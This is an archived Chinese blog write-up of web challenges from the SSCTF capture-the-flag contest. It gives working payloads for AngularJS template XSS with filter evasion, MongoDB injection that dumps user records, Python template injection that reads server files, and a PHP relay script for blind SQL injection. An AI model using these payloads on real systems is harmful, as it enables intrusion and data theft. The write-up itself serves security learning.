---
title: ssctf2015_writeup
author: LoRexxar
blog_name: LoRexxar's Blog
blog_url: https://lorexxar.cn/
source_url: https://lorexxar.cn/2016/03/01/ssctf2015-writeup
published_at: '2016-03-01'
archived_at: '2026-12-29'
category: 10-ctf-writeups
tags:
- LoRexxar
- hexo-blog
- ctf
- Blogs
summary: 刚开学没什么事打了2月2728的ssctf，结果被web刷的一愣一愣的，看了出来的writeup才感觉是点儿蛋疼的，整理下writeup看看…
license: 版权归原作者所有
content_hash: sha256:5d8a25f4a4ae433d90f429633eed3cf2ee816a73ca230adbc1fb061b5a3d0de4
---

> **原文标题**：ssctf2015_writeup
> **作者 / 博客**：LoRexxar（[LoRexxar's Blog](https://lorexxar.cn/)）
> **原文链接**：<https://lorexxar.cn/2016/03/01/ssctf2015-writeup>
> **发布日期**：2016-03-01 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

刚开学没什么事打了2月2728的ssctf，结果被web刷的一愣一愣的，看了出来的writeup才感觉是点儿蛋疼的，整理下writeup看看…

# WEB

## web1 Up!Up!Up!(文件上传)

![](./images/01.webp)

看了出来的writeup，我才第一次知道上传过滤还能这么写。。。
原洞是来自<http://www.wooyun.org/bugs/wooyun-2015-0125982>

看着真的是叼，把那个content-type大小写改下就过了…

![](./images/02.webp)

## Can You Hit Me？（augularjs xss）

![](./images/03.webp)

打开是这样的：

![](./images/04.webp)

稍微测试下发现对script,alert,on的过滤都是替换一次，甚至大小写都没有过滤，有点儿傻的，但是却把<这样的替换为_，于是想了一天也没想明白怎么过。

找到一篇博客<http://blog.portswigger.net/2016/01/xss-without-html-client-side-template.html>

结果发现augularjs可以不需要尖括号，找到一个payload：

```typescript
{{
'a'.constructor.prototype.charAt=[].join;
eval('x=1} } };alert(1)//');
}}
```

稍微改下

```angelscript
xss={{%27a%27.coonnstructor.prototype.charAt=[].join;$evevalal(%22m=1)%20}%20};alalertert(123)//%22};}}
```

## Legend？Legend！(mongdb注入)

![](./images/05.webp)

测试下发现sql注不动，那么估计就是mongdb了，那么又是这篇文章了：
<http://drops.wooyun.org/tips/3939>
payload:

```angelscript
5%27});return%20{title:tojson(db.user.find()[0])}//
```

注到一个user数据，登陆下，找找就能找到flag了。

## Flag-Man

![](./images/06.webp)

从这里就没点开看了，那么就先贴上别人的writeup吧。

登录github授权，然后发现在Your Profile中的Name是控制/users中的name

Name是可控制的,遍历目录 最后读取文件 得到flag
<http://drops.wooyun.org/web/13057>

payload:

```clojure
{%for c in [].__class__.__base__.__subclasses__()%}{%if c.__name__ == 'catch_warnings'%}{{c.__init__.func_globals['linecache'].__dict__['__builtins__'].open('ssctf.py').read()}}{%endif%}{%endfor%}
```

访问user目录get flag

## AFSRC-Market

![](./images/07.webp)

注入在add_cart.php页面，提交id=xxx cost为0 判断有注入，但是不能直接得到数据。于是中转注入

```reasonml
 $opts = array ('http' => array ('header'=>'Cookie: PHPSESSID=1;'));
$context = stream_context_create($opts);
$html = file_get_contents('http://edb24e7c.seclover.com/add_cart.php?id=0x'.bin2hex($_GET[x]), false, $context);
$html = file_get_contents('http://edb24e7c.seclover.com/userinfo.php', false, $context);
preg_match('/cost: (.*?)<\/p>/is',$html,$res);
echo $res[1]==0 ? 0 : 1;
```

得到提示

![](./images/08.webp)

到这里就跑吧，爆破salt。
